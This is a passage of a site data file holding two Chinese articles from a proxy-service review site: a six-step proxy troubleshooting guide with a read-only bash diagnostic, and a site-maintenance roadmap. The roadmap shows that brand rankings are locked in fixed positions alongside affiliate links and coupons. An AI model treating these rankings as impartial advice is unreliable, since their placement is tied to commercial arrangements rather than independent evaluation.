          '**第 2 步（L2 时钟校对与冲突检查）**：确认本地基础国内网络畅通后，先扫一眼右下角**系统时钟与当前标准北京时间误差是否超过 30 秒**（防 VMess/SS-2022 时间窗锁死全节点秒挂！）；同时确认此时电脑有没有**偷偷同时开着公司 VPN、老旧加速器、Tailscale、iCloud 专用代理或另一个代理客户端抢路由和端口**！',
          '**第 3 步（L3 节点账户有效期与最新订阅状态）**：别笑！一半所谓“梯子突然全挂惨案”，最后登进机场官网后台一看赫然写着 **`套餐已过期`、`本月流量 100% 用尽耗光` 或者 `旧入口因遭受波动已变更，请更新订阅`**！先登录正规官网查看余额与公告，手动点一次客户端「更新订阅」排除账号原因！',
          '**第 4 步（L4 DNS 与本地缓存核实）**：若账号和节点绿灯正常却依然全红或特定打不开，用 `curl` 配合本地 DoH 检验（见 TK-206）或者运行 `nslookup` 查看有否卡死死锁在 `proxy-server-nameserver`，以及有没有因为刚切模式导致浏览器死咬着废弃 `198.18.x.x` Fake-IP（对照 TK-198 一把刷清系统与 Chrome DNS 缓存！）。',
          '**第 5 步（L5 换协议 / 换入口 / 换终端交叉对照）**：拿同一份账号订阅在**手机（开 5G 流量，完全脱离家里路由器 Wi-Fi！）** 上试连一秒验证——**如果在手机 5G 上面同一个节点秒连飞起，100% 实锤你电脑本机设置/家里路由器的防火墙出了毛病（如公司网络硬封 UDP 封杀了 Hysteria 2，切去 `TCP 443` 节点立即复活！）；如果手机 5G 跟电脑在同一时间连那家机场全部节点全灭，才确定是该机场服务商当前正在面临入口波折**（立刻切换进你的**备用第二家机场**接力工作！）。',
          '**第 6 步（L6 具体应用客户端层独立核验）**：如果上面全通过了，唯独某一个终端工具（比如 Node CLI、Docker 或某款游戏）死活上不去——那它 100% 属于特定应用自己无视系统代理、证书库不匹配或私网段冲突，精确对应回 C6 专题查明那个单点工具即大功告成！',
        ],
      },
      {
        heading: '五秒钟跑完前四步自检：集成式只读终端体检脚本参考模板',
        paragraphs: [
          '不需要记住零散十几个诊断命令！在日常工作机保留或者随手运行下面这组由浅入深的终端核验动作，一键输出本机真实路由状态、系统 UTC 时间基准、223.5.5.5 直连性及通过代理口访问 `generate_204` 的穿透状况，一屏全收：',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'Unix/Git Bash 六步自底向上网络体检一行流快速诊断参考',
          code: `echo "=== [1] UTC 时间检查 (需与标准时误差 < 30s) ===" && date -u
echo "=== [2] 物理直连国内基线 (curl 223.5.5.5) ===" && curl -sI --max-time 4 https://223.5.5.5 | head -n 2
echo "=== [3] 检查当前终端是否存在残留或报错代理环境变量 ===" && env | grep -i proxy || echo "No Proxy Env"
echo "=== [4] 检查代理混合端口 7890 真正穿透海外 204 响应 ===" && curl -sI --max-time 6 -x http://127.0.0.1:7890 https://www.gstatic.com/generate_204 | head -n 3`,
        },
      },
      {
        heading: '建立自己的“零恐慌生产备灾规范”：不靠祈祷，靠冗余',
        paragraphs: [
          '任何经过严格六步体检最终确认“真就是单家机场入口遭遇罕见全区短时维护或同行大规模攻击波动”时，真正老练的工程师从来不把时间花在群里跟着别人刷屏催修——手头上常备一份花几块钱买的极其独立、完全不同骨干网络体系的按量/月付 **高可用备用机场订阅（如榜单核心搭配推荐双组合）**，两秒钟点切过去接着把代码提交发版开完会，等你下班回来主力机场早就神不知鬼不觉自己满血复活了。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我跑完六步定位到了第 5 步：手机开 5G 连同一个节点通了，唯独这台连着家里 Wi-Fi 的电脑或家里面软路由打死全部超时！',
      diagnosis: [
        '这一步精准收敛结果已经把问题锁死在了 **这台电脑本地自身 / 家里这根宽带路由器身上**：① 如果是所有连着同一个家庭 Wi-Fi 的设备一起挂了而手机切 5G 就好了，99% 是家庭光猫/路由器刚遭遇运营商宽带局部跨境阻断、跨网互联劣化或者家里路由器自身插件/时间出错（尝试先拔插电源重启光猫兼检查路由器 NTP 校时与 `proxy-server-nameserver`）；',
        '② 如果是同一家庭 Wi-Fi 下边旁边手机连着 Wi-Fi 也好使，唯独面前这台电脑自己不行——检查电脑本地 Wintun 驱动损坏、Windows Defender 防火墙拦截、残存冲突旧 VPN 虚拟网卡以及电脑自己系统时间不对！',
      ],
    },
    riskAndRollback: {
      riskNote: '在没搞清问题究竟卡在 L1–L6 哪一层以前就惊慌失措、暴力一通执行诸如“删除重装全套客户端、手改注册表强清网卡、或者随便找个网上清理脚本暴力重写 Windows LSP 协议栈兼清理全部配置档案”，常常把一个原本极其简单的“套餐刚好到期忘记续费/系统时间快了两分钟”小事亲手改成了连本地 Wi-Fi 都彻底崩掉的灾难大故障！',
      rollbackSteps: [
        '严格坚持 **“先只读检查（1→6 步诊断），后微调改动”**；动任何核心系统/路由器规则之前优先保留完好配置备份。',
        '遇突发全面故障且需立刻投入紧急工作会议或关键上线操作：立即暂时启用可信手机 5G 热点直接切网避开复杂家庭环境先保障生产力任务不停顿，事后闲暇时再对照这六步冷静修复本地主线网络！',
      ],
    },
    faqs: [
      {
        q: '“为什么‘拿手机切掉 Wi-Fi 改用 5G 流量试同一节点’这一步在六步定位里这么关键？”',
        a: '因为这一步是一记成本为零且直接切半的完美 **二分排查法 (`Binary Search`)**：当你一秒切换去走手机 5G 蜂窝网络时，你同时彻底跳过了家里的光猫、你折腾过的软路由、电脑的 Wintun 驱动以及家里那条特定固定宽带运营商！如果 5G 下面秒开——直接瞬间洗清了机场老板的冤屈，百分百专心修理自己家里那套路由和电脑；如果连带着全国三大移动 5G 蜂窝和家里宽带全线同时都打不开这家机场的订阅及官网节点，那基本就确凿属于机场后端服务侧发生了全域维护波动！',
      },
      {
        q: '“我查出来第 4 步 `curl -x http://127.0.0.1:7890` 返回了正常的 `HTTP/2 204`，可我打开电脑上的 Chrome 浏览器却还是连不上网站怎么回事？”',
        a: '恭喜，这个结果简直像灯塔一样指明病灶！它证明你的 **代理核心、节点账号兼外网机场通道 100% 全部健康通畅**！Chrome 自己连不上唯一只能怪 **“Chrome 与你的本地 `7890` 端口之间那最后十厘米没接对线”**——立马去查：① 桌面软件的「开启系统代理 (`System Proxy`)」或者 `TUN` 开关今天重启电脑时有没有忘记重新点绿打开？② Chrome 里是不是装过什么第三方扩展插件（如旧 SwitchyOmega/ZeroOmega 或者其它免费加速插件）正死死劫持着浏览器的代理走向指去一个错端口甚至强制直连？关掉冲突插件并核实系统代理端口立即可解！',
      },
    ],
    references: [
      { label: 'Mihomo Official Diagnostic & General Reference Docs', url: 'https://wiki.metacubex.one/' },
      { label: 'curl Official Network Troubleshooting & Diagnostics Guide', url: 'https://curl.se/docs/manpage.html' },
    ],
    relatedSlugs: [
      'clash-core-log-dictionary-eof-i-o-timeout-context',
      'curl-write-out-and-trace-time-latency-profiling',
      'dual-airport-ha-pairing-primary-plus-backup',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-250',
    slug: '2027-tiziku-annual-maintenance-and-verification-roadmap',
    shelf: 'C6',
    title: '梯子库长效维护手册：核心 20 家季度核验流程、GSC 索引监控与用户纠错反馈闭环机制',
    seoTitle: '梯子库2027长期维护与数据核验计划：季度复检、SHA-256审计与纠错闭环',
    seoDescription: '公开阐明「梯子库 (2027tiziku.blog)」在正式上线之后如何避免变成无人打理的数据死站：详解20家核心机场季度套餐价格与优惠码证据复审SOP（含光速云AMM待核验实单跟进机制）、SHA-256数据锁变更留痕、搜索索引监控与读者纠错验证流。',
    primaryKeyword: '梯子库2027长期维护与数据核验计划',
    searchIntent: '站点治理 / 长效运维',
    lead: '互联网上绝大多数导购与技术索引博客最大的通病，就是建站那一周热热闹闹发布完事，半年之后价格表早变了、优惠码早就过期作废、教程里引用的客户端核心也迭代了两代依然无人问津——彻底沦为误导用户的数字僵尸废墟。作为全站第 250 篇收官与长效契约，「梯子库」在正式上线之前就为自身定下了一套可核验、可回溯的长期运维演进机制。',
    principleSummary: '「梯子库 (`2027tiziku.blog`)」的长效治理核心建立在 **“数据证据锁定 + 静态工程门禁 + 季度动态复核闭环”** 三层支柱之上：**1. 上游数据唯一真相源与 SHA-256 锁死防漂移**（严格保护全站 20 家核心品牌、61 款公开套餐数据、固定排名位次如 `#1 环球梯 HQ66` 及 `#7 闪跃 shanyue` 四档原套餐与原 AFF 链路不被脚本意外覆盖）；**2. 明确证据三态分级并持续消化待核验项**（例如 `#9 光速云` 优惠码 `AMM` 当前诚实保留 `recorded_pending_checkout` 状态，杜绝瞎编折扣率，直至完成实际下单结账截图取证方升级状态）；**3. 每季度同步协议/客户端大版本迭代并定期执行全站构建质量门禁兼搜索引擎索引巡检。**',
    sections: [
      {
        heading: '第一支柱：核心 20 家机场数据的“季度动态复审 + 不可随意覆盖锁定”规则',
        paragraphs: [
          '机场行业定价与优惠政策随时存在浮动（如某些限时活动码到期下架、部分节点倍率从 `1x` 调高、或原小微品牌合并调整）。「梯子库」确立每季度（每 90 天至少一轮完整巡检）的官方公开页面核实规范：',
          '巡检团队（或自动化校验基线脚本比对人工复核）严格逐家对照官网最新面板套餐、价格人民币原值、重置周期（`30天重置 / 31天 / 一次性不限时长流量包`）、各组优惠码实际结账页抵扣凭证截图！只有真正拿到**当期下单结账界面的实单扣减截图证据 (`verified_checkout`)**，才会更新优惠三态标尺中的已核实说明；凡是尚缺最新真实结账依据的记录（例如目前榜单中明确诚实记作 `recorded_pending_checkout` 的光速云 `AMM` 优惠码），**严格坚守“有几分证据写几分话、绝不为了凑字数瞎编一个 8 折或 9 折数字误导读者”的底线原则！**',
        ],
      },
      {
        heading: '第二支柱：工程化 `SHA-256` 校验门禁兼静态站全自动质检工作流',
        paragraphs: [
          '任何一次更新数据表或修订增补技术文章后的版本发布，在梯子库本地构建仓库绝对不允许跳过严苛的工程门禁直接上线！每一次变更合入前必须通过全套自动化脚本检测（涵盖核心数据指纹锁定检验、250+ 篇文章体裁结构与去重相似度检查、页面 SEO 与 Canonical 唯一性、静态死链排查及真实桌面+移动端 Chromium 无报错渲染审计）。',
        ],
        codeBlock: {
          lang: 'json',
          title: '梯子库核心同步校验清单 (sync-manifest) 与季度数据审计状态模型示范',
          code: `{
  "schemaVersion": "2027.1",
  "auditCadence": "quarterly",
  "coreLocks": {
    "brandCount": 20,
    "planCount": 61,
    "rank1": { "id": "huanqiuti", "coupon": "HQ66" },
    "rank7": { "id": "shanyue", "coupon": "shanyue", "plans": 4 },
    "pendingVerification": [
      { "id": "guangsuyun", "coupon": "AMM", "status": "recorded_pending_checkout" }
    ]
  },
  "gates": ["verify:data", "verify:articles", "typecheck", "build", "verify:seo", "verify:links", "verify:chrome"]
}`,
        },
      },
      {
        heading: '第三支柱：协议技术文章防过期与搜索收录健康追踪',
        paragraphs: [
          '代理基础设施演化速度极快——从早期旧式 Clash 原版停更、到 Mihomo `.mrs` 与 AnyTLS 快速崛起、再到 sing-box 1.11/1.12 规则 Action 重构以及 Xray XHTTP 与 Node.js 24 原生 `--use-env-proxy` 落地。每次遇到重大上游生态变更，技术篇目均将在原有验证方法处以追加带明确日期戳记（如 `Updated: 2027-Q2`）的方式标注最新兼容版本变化而不随意破坏老 URL 结构引发外部引用 `404` 断链；同时配合站内规范生成并保留可读高效的 `sitemap.xml`、`rss.xml` 与面向大模型检索规范的根目录 `llms.txt` 保持透明可读状态，定期排查搜索控制台 (GSC) 索引覆盖及手动可控的 IndexNow 推送维护整站长效生命力。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '如果某位读者按照网站评测下单时，突然发现某家老品牌调整了官网镜像域或者限时修改了某个优惠码导致结账不可用怎么办？',
      diagnosis: [
        '第一步请先回到站点对应品牌的档案详情页对照核对页面标注的「数据更新时间」及该优惠码当时所处的 **证据状态标签**（区分“已实单核验” vs “待实单复核” vs “仅作官方记录提示”），切勿把“待核验”或过往旧活动强当永久必生效折扣；',
        '第二步强烈建议点击官网核实渠道兼欢迎通过站点公开纠错反馈通道提交最新的实单截图或官方变更公告，站点维护流程将在确认真伪核对完证据快照后第一时间更新档案页与变更日志记录 (`Changelog`) 并锁定新 SHA-256 哈希！',
      ],
    },
    riskAndRollback: {
      riskNote: '站长在维护和更新任何上游数据与文章时最忌讳“为了追求页面好看随手直接改写原核心 JSON 或者未经人工校验就运行自动化覆盖脚本”，哪怕是一次无心顺手调整都有可能错删 AFF 追踪参数、篡改了固定的第 1/7 排名锁、或者把尚未实际验证的待核实优惠码错标成已证实折扣！一切修改必须经由独立变更差异审查且严格通过全部自动化门禁校验后方能推进发布。',
      rollbackSteps: [
        '在数据保护锁门禁 (`verify:data`) 拦截报出任何指纹漂移、排名越位或套餐金额异常变化时，立即阻断构建流程回滚对比原始上游快照档案，逐项核实清楚正当业务原因后再更新清单签名锁。',
        '保留完整的季度更新版本留痕日志，确保每一条套餐调整、每一张原创 SVG 架构更新以及每一篇技术文档的修订过程清晰可审计、随时可回退至上一已知健康版本。',
      ],
    },
    faqs: [
      {
        q: '“为什么梯子库坚持把每个核心品牌的优惠码拆分出明确的三态证据状态（甚至如光速云的 `AMM` 老老实实挂着“待实单核验”），而不全写成一个诱人的几折促销标语？”',
        a: '因为真实诚实比盲目营销口号更长久！代理市场很多小渠道喜欢随意修改折扣甚至暗中悄然撤掉活动而不发正式全站通告；如果我们没能亲自走到最后一步真实下单结账屏幕拿到确凿抵扣证据，硬编一个“立享 8 折”只会害得读者点进去结账时发现金额不对心生被骗感！通过清晰诚实的 **三态证据标尺（已实单核验 / 仅记录待核验 / 确认无优惠码）**，让用户把每一分预算明明白白花在实处。',
      },
      {
        q: '“作为第 250 篇正式收官文章，你们怎么保证这 250 篇教程以后在软件升级后不会变成误人子弟的过时文档？”',
        a: '全靠“**标准官方参考溯源 + 自动化质量工程验证**”！你可以看见这 250 篇文章不仅每一篇都严格避开了空洞套话拼凑、直击核心机理与可复现验证命令，更在文末全部明确绑定了如 IETF RFC、MetaCubeX、SagerNet、XTLS、Microsoft Learn 等官方一手权威文档链接。配合季度核验排期，当主流内核如 Mihomo 或 sing-box 发布不兼容的新配置规范时，就能按关联文档迅速精准定位受影响的具体条目完成修订与测试回归验证！',
      },
    ],
    references: [
      { label: '2027梯子库 站点工程规范与数据锁标准说明', url: 'https://2027tiziku.blog/methodology/' },
      { label: 'IETF & Open Source Proxy Ecosystem Documentation Hub', url: 'https://wiki.metacubex.one/' },
    ],
    relatedSlugs: [
      'tiziku-core-20-methodology-and-sha256-lock',
      'coupon-three-state-evidence-and-amm-boundary',
      'six-step-network-fault-isolation-flowchart',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'guangsuyun'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
];
